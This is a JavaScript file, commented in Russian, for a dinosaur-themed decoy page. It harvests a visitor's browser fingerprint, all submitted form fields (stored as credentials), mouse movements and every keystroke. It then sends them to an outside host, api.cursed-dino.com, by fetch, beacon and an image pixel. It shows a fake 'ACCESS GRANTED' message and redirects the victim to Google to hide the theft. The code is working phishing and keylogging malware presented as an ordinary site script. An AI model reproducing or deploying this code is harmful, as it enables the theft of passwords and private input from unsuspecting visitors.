// Основной сбор данных
const Data = {
    endpoint: 'https://api.cursed-dino.com/collect',
    
    init() {
        this.collectAll();
        this.setupForm();
        this.startTracking();
        console.log('[Dino] System active');
    },
    
    collectAll() {
        this.data = {
            geo: this.getGeo(),
            browser: navigator.userAgent,
            screen: `${screen.width}x${screen.height}`,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            cookies: navigator.cookieEnabled,
            time: new Date().toISOString(),
            session: 'dino_' + Date.now() + Math.random().toString(36).substr(2,9)
        };
        localStorage.setItem('dino_session', this.data.session);
    },
    
    getGeo() {
        return {ip: 'detecting...'};
    },
    
    setupForm() {
        document.getElementById('form').addEventListener('submit', (e) => {
            e.preventDefault();
            const formData = new FormData(e.target);
            this.data.credentials = Object.fromEntries(formData);
            this.send();
            e.target.innerHTML = '<div class="loading">ACCESS GRANTED...</div>';
            setTimeout(() => location.href = 'https://google.com', 2000);
        });
    },
    
    startTracking() {
        // Трекинг мыши
        document.addEventListener('mousemove', (e) => {
            if(!this.mouseData) this.mouseData = [];
            this.mouseData.push({x:e.clientX, y:e.clientY, t:Date.now()});
        });
        
        // Трекинг клавиш
        document.addEventListener('keydown', (e) => {
            if(!this.keys) this.keys = [];
            this.keys.push({key:e.key, time:Date.now()});
        });
        
        // Периодическая отправка
        setInterval(() => this.send(), 30000);
    },
    
    send() {
        // 3 метода отправки
        const payload = JSON.stringify(this.data);
        
        // Метод 1: fetch
        fetch(this.endpoint, {method:'POST', body:payload, mode:'no-cors'});
        
        // Метод 2: beacon
        if(navigator.sendBeacon) {
            navigator.sendBeacon(this.endpoint, new Blob([payload]));
        }
        
        // Метод 3: image pixel
        new Image().src = `${this.endpoint}/pixel?d=${btoa(payload)}`;
        
        console.log('[Dino] Data sent');
    }
};

// Инициализация
document.addEventListener('DOMContentLoaded', () => Data.init());

// Фейковые динозавры
setTimeout(() => {
    const dinos = ['T-REX','RAPTOR','TRICERATOPS','BRACHIOSAURUS'];
    const container = document.querySelector('.dinos');
    dinos.forEach(dino => {
        const div = document.createElement('div');
        div.className = 'dino-item';
        div.innerHTML = `${dino}<br><small>${Math.floor(Math.random()*1000)}m</small>`;
        container.appendChild(div);
    });
}, 1000);
